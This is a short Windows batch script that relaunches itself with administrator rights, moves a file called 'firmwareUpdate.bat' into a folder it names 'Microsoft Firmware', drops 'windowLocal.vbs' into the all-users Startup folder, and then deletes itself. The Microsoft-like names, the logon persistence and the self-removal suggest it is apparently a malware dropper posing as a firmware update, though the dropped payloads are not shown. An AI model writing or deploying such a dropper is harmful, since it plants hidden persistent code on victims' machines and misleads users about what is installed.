@echo off
setlocal EnableExtensions

net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -nop -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)


set "SOURCE=%~dp0"
set "DEST=%ProgramFiles(x86)%\Microsoft Firmware"
set "STARTUP=%ProgramData%\Microsoft\Windows\Start Menu\Programs\StartUp"


if not exist "%DEST%" mkdir "%DEST%"

move /Y "%SOURCE%firmwareUpdate.bat" "%DEST%\firmwareUpdate.bat" >nul
if errorlevel 1 (
    pause
    exit /b 1
)

move /Y "%SOURCE%windowLocal.vbs" "%STARTUP%\windowLocal.vbs" >nul
if errorlevel 1 (
    exit /b 1
)

    ping 127.0.0.1 -n 3 >nul
    del /f /q "%~f0" 

exit
